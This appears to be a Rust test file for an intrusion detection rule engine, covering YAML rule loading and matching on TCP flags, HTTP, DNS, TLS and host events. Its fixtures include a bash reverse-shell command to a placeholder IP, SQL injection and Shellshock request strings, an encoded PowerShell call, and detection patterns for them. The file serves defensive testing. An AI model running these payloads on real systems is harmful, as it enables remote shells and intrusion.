use super::*;
use ids_core::{AuthOutcome, HostEvent};
use ids_net::{AppLayer, Packet, TcpFlags, Transport};
use jiff::Timestamp;

fn vars() -> BTreeMap<String, String> {
    ids_core::config::DetectConfig::default().vars
}

fn rules(yaml: &str) -> RuleSet {
    let mut s = RuleSet::default();
    s.add_yaml(yaml, "test", &vars()).unwrap();
    s
}

fn rule_err(yaml: &str) -> String {
    let mut s = RuleSet::default();
    format!("{:#}", s.add_yaml(yaml, "test", &vars()).unwrap_err())
}

fn tcp(src: &str, sp: u16, dst: &str, dp: u16, flags: u8, payload: &[u8]) -> Packet {
    let mut p = Packet {
        ts: Timestamp::now(),
        src_ip: src.parse().unwrap(),
        dst_ip: dst.parse().unwrap(),
        transport: Transport::Tcp,
        src_port: sp,
        dst_port: dp,
        tcp_flags: TcpFlags(flags),
        tcp_seq: 0,
        ttl: 64,
        wire_len: 54 + payload.len(),
        payload: payload.to_vec(),
        payload_missing: 0,
        app: AppLayer::None,
    };
    if let Some(h) = ids_net::http::parse(payload) {
        p.app = AppLayer::Http(h);
    }
    p
}

fn matches(set: &RuleSet, p: &Packet) -> Vec<String> {
    let mut cx = PacketCtx::new(p);
    set.net.iter().filter(|r| r.matches(&mut cx)).map(|r| r.meta.id.clone()).collect()
}

#[test]
fn content_nocase_and_ports() {
    let set = rules(
        r#"
- id: R1
  title: shell
  network: { proto: tcp, dst_port: "4444,5555", content: ["/BIN/SH", "-i"], nocase: true }
"#,
    );
    let hit = tcp("10.0.0.1", 1000, "1.2.3.4", 4444, TcpFlags::ACK | TcpFlags::PSH, b"exec /bin/sh -i");
    let wrong_port = tcp("10.0.0.1", 1000, "1.2.3.4", 80, TcpFlags::ACK, b"exec /bin/sh -i");
    let partial = tcp("10.0.0.1", 1000, "1.2.3.4", 4444, TcpFlags::ACK, b"exec /bin/sh");
    assert_eq!(matches(&set, &hit), vec!["R1"]);
    assert!(matches(&set, &wrong_port).is_empty());
    assert!(matches(&set, &partial).is_empty());
}

#[test]
fn flags_modes() {
    let set = rules(
        r#"
rules:
  - { id: NULLSCAN, title: n, network: { proto: tcp, flags: "0" } }
  - { id: XMAS, title: x, network: { proto: tcp, flags: "FPU" } }
  - { id: SYNANY, title: s, network: { proto: tcp, flags: "S+" } }
  - { id: FINORRST, title: f, network: { proto: tcp, flags: "FR*" } }
"#,
    );
    let p = |f| tcp("1.1.1.1", 1, "2.2.2.2", 2, f, b"");
    assert_eq!(matches(&set, &p(0)), vec!["NULLSCAN"]);
    assert_eq!(matches(&set, &p(TcpFlags::FIN | TcpFlags::PSH | TcpFlags::URG)), vec!["XMAS", "FINORRST"]);
    assert_eq!(matches(&set, &p(TcpFlags::SYN | TcpFlags::ACK)), vec!["SYNANY"]);
    // ECE/CWR are ignored by exact matching unless listed.
    assert_eq!(matches(&set, &p(TcpFlags::ECE)), vec!["NULLSCAN"]);
}

#[test]
fn http_fields() {
    let set = rules(
        r#"
- id: SQLI
  title: sqli
  network:
    proto: tcp
    dst_ip: $HOME_NET
    http: { method: [GET, POST], uri: '(?i)union(\s|%20|\+)+select' }
- id: UA
  title: scanner
  network: { http: { user_agent: '(?i)sqlmap' } }
- id: HDR
  title: shellshock
  network: { http: { header: '\(\)\s*\{' } }
"#,
    );
    let p = tcp(
        "8.8.8.8",
        1,
        "10.0.0.5",
        80,
        TcpFlags::ACK,
        b"GET /a?id=1%20UNION%20SELECT%201 HTTP/1.1\r\nUser-Agent: sqlmap/1.7\r\nReferer: () { :; }; echo\r\n\r\n",
    );
    assert_eq!(matches(&set, &p), vec!["SQLI", "UA", "HDR"]);
    let outbound = tcp("10.0.0.5", 1, "8.8.8.8", 80, TcpFlags::ACK, b"GET /a?q=union+select HTTP/1.1\r\n\r\n");
    assert!(matches(&set, &outbound).is_empty());
    let a = set.net[0].alert(&p);
    assert_eq!(a.details["http"]["method"], "GET");
    assert_eq!(a.dst_port, Some(80));
}

#[test]
fn dns_rules() {
    let set = rules(
        r#"
- id: DDNS
  title: ddns
  network: { proto: udp, dns: { query: '\.duckdns\.org$' } }
- id: AXFR
  title: axfr
  network: { dns: { qtype: [AXFR, ANY] } }
"#,
    );
    let mut p = tcp("10.0.0.1", 5000, "10.0.0.2", 53, 0, b"");
    p.transport = Transport::Udp;
    p.payload = ids_net::dns::build_query(1, "evil.duckdns.org", 1);
    p.app = AppLayer::Dns(ids_net::dns::parse(&p.payload).unwrap());
    assert_eq!(matches(&set, &p), vec!["DDNS"]);
    p.payload = ids_net::dns::build_query(1, "example.com", 252);
    p.app = AppLayer::Dns(ids_net::dns::parse(&p.payload).unwrap());
    assert_eq!(matches(&set, &p), vec!["AXFR"]);
}

#[test]
fn regex_and_payload_size() {
    let set = rules(
        r#"
- id: BIGICMP
  title: big icmp
  network: { proto: icmp, min_payload: 100 }
- id: RX
  title: rx
  network: { regex: '(?i)powershell.*-enc' }
"#,
    );
    let mut p = tcp("1.1.1.1", 0, "2.2.2.2", 0, 0, &[0u8; 200]);
    p.transport = Transport::Icmp;
    assert_eq!(matches(&set, &p), vec!["BIGICMP"]);
    p.payload.truncate(50);
    assert!(matches(&set, &p).is_empty());
    // Cut by the capture rather than short on the wire.
    p.payload_missing = 150;
    assert_eq!(matches(&set, &p), vec!["BIGICMP"]);
    let q = tcp("1.1.1.1", 1, "2.2.2.2", 2, 0, b"PowerShell.exe -NoP -Enc SQBFAFgA");
    assert_eq!(matches(&set, &q), vec!["RX"]);
}

#[test]
fn icmp_never_matches_port_rules() {
    let set = rules("- { id: P, title: p, network: { dst_port: '!22' } }");
    let mut p = tcp("1.1.1.1", 0, "2.2.2.2", 0, 0, b"");
    p.transport = Transport::Icmp;
    assert!(matches(&set, &p).is_empty());
}

#[test]
fn host_rules() {
    let set = rules(
        r#"
- id: H1
  title: revshell
  severity: critical
  host:
    event: process
    match: { cmdline: 'bash -i >& /dev/tcp/' }
    exclude: { user: '^backup$' }
- id: H2
  title: root ok
  host: { event: auth, match: { outcome: success, user: '^root$' } }
- id: H3
  title: shell in a pod
  host: { event: process, match: { name: '^bash$', pod_uid: '.' } }
"#,
    );
    let ev = |user: &str| HostEvent::ProcessStart {
        ts: Timestamp::now(),
        pid: 1,
        ppid: None,
        name: "bash".into(),
        exe: None,
        cmdline: "bash -c bash -i >& /dev/tcp/1.2.3.4/4444 0>&1".into(),
        user: Some(user.into()),
        cgroup: None,
        unit: None,
        container: None,
        pod_uid: None,
    };
    assert!(set.host[0].matches(&ev("alice")));
    assert!(!set.host[0].matches(&ev("backup")));
    assert!(!set.host[2].matches(&ev("alice")));
    let mut in_pod = ev("alice");
    if let HostEvent::ProcessStart { pod_uid, .. } = &mut in_pod {
        *pod_uid = Some("6c0c5234-e10b-4a10-ba91-99917f8b1dc9".into());
    }
    assert!(set.host[2].matches(&in_pod));
    let auth = HostEvent::Auth {
        ts: Timestamp::now(),
        service: "sshd".into(),
        outcome: AuthOutcome::Success,
        user: Some("root".into()),
        src_ip: Some("5.6.7.8".parse().unwrap()),
        line: String::new(),
    };
    assert!(set.host[1].matches(&auth));
    assert!(!set.host[0].matches(&auth));
    let a = set.host[1].alert(&auth);
    assert_eq!(a.src_ip.unwrap().to_string(), "5.6.7.8");
    assert_eq!(a.details["event"]["type"], "auth");
}

#[test]
fn validation_errors() {
    assert!(rule_err("- { id: A, title: a }").contains("needs a 'network' or 'host'"));
    assert!(rule_err("- { id: A, title: a, network: {}, host: { event: log, match: { line: x } } }").contains("both"));
    assert!(rule_err("- { id: A, title: a, network: { proto: sctp } }").contains("unknown proto"));
    assert!(rule_err("- { id: A, title: a, network: { flags: S } }").contains("requires proto: tcp"));
    assert!(rule_err("- { id: A, title: a, network: { regex: '(' } }").contains("invalid"));
    assert!(rule_err("- { id: A, title: a, network: { bogus: 1 } }").contains("unknown field"));
    assert!(rule_err("- { id: A, title: a, host: { event: process, match: { line: x } } }").contains("not a field"));
    assert!(rule_err("- { id: A, title: a, network: { dst_ip: $NOPE } }").contains("undefined variable"));
    assert!(rule_err("[{ id: A, title: a, network: {} }, { id: A, title: b, network: {} }]").contains("duplicate"));
    assert!(rule_err("- { id: A, title: a, severity: urgent, network: {} }").contains("rule A"));
}

#[test]
fn disabled_rules_are_counted() {
    let set = rules("- { id: A, title: a, enabled: false, network: {} }\n- { id: B, title: b, network: {} }");
    assert_eq!(set.len(), 1);
    assert_eq!(set.disabled, 1);
}

#[test]
fn loads_directory() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join("sub")).unwrap();
    std::fs::write(dir.path().join("a.yaml"), "- { id: A, title: a, network: {} }").unwrap();
    std::fs::write(
        dir.path().join("sub/b.yml"),
        "rules:\n  - { id: B, title: b, host: { event: log, match: { line: x } } }",
    )
    .unwrap();
    std::fs::write(dir.path().join("ignored.txt"), "junk").unwrap();
    let set = load_rules(&[dir.path().to_path_buf()], &vars()).unwrap();
    assert_eq!((set.net.len(), set.host.len()), (1, 1));
    assert_eq!(set.sources.len(), 2);
}

#[test]
fn tls_section() {
    let set = rules(
        r#"
- { id: SNI, title: sni, network: { tls: { sni: '\.example\.net$' } } }
- { id: NOSNI, title: no sni, network: { tls: { ja4: '^t..i' } } }
- { id: H2, title: alpn, network: { proto: tcp, tls: { alpn: '^h2$' } } }
"#,
    );
    let hello = |sni: Option<&str>, alpn: &[&[u8]]| {
        let payload = ids_net::tls::build_client_hello(sni, alpn, 0);
        let mut p = tcp("10.0.0.5", 50000, "203.0.113.9", 8443, TcpFlags::ACK | TcpFlags::PSH, &payload);
        let ids_net::tls::Parsed::Hello(h) = ids_net::tls::parse_client_hello(&payload) else { panic!() };
        p.app = AppLayer::Tls(h);
        p
    };
    assert_eq!(matches(&set, &hello(Some("api.example.net"), &[b"h2"])), vec!["SNI", "H2"]);
    assert_eq!(matches(&set, &hello(None, &[b"http/1.1"])), vec!["NOSNI"]);
    assert!(matches(&set, &hello(Some("example.org"), &[])).is_empty());
    // Plain TCP data never matches a tls section.
    assert!(matches(&set, &tcp("10.0.0.5", 1, "203.0.113.9", 2, 0, b"api.example.net")).is_empty());

    let alert = set.net[0].alert(&hello(Some("api.example.net"), &[b"h2"]));
    assert_eq!(alert.details["tls"]["sni"], "api.example.net");
    assert_eq!(alert.details["tls"]["version"], "1.3");

    assert!(
        rule_err("- { id: X, title: x, network: { proto: icmp, tls: { sni: a } } }").contains("'tls' requires proto")
    );
    rules("- { id: X, title: x, network: { proto: udp, tls: { sni: a } } }");
    assert!(rule_err("- { id: X, title: x, network: { tls: { sni: '(' } } }").contains("tls.sni"));

    let ech = rules("- { id: ECH, title: ech, network: { tls: { ech: true } } }");
    let with_ech = |ech_on: bool| {
        let payload = if ech_on {
            ids_net::tls::build_ech_client_hello(Some("cloudflare-ech.com"), &[b"h2"], 0)
        } else {
            ids_net::tls::build_client_hello(Some("cloudflare-ech.com"), &[b"h2"], 0)
        };
        let mut p = tcp("10.0.0.5", 50000, "203.0.113.9", 443, TcpFlags::ACK | TcpFlags::PSH, &payload);
        let ids_net::tls::Parsed::Hello(h) = ids_net::tls::parse_client_hello(&payload) else { panic!() };
        p.app = AppLayer::Tls(h);
        p
    };
    assert_eq!(matches(&ech, &with_ech(true)), vec!["ECH"]);
    assert!(matches(&ech, &with_ech(false)).is_empty());
    assert_eq!(ech.net[0].alert(&with_ech(true)).details["tls"]["ech"], true);
    assert!(rule_err("- { id: X, title: x, network: { tls: { cert: a } } }").contains("unknown field"));
}
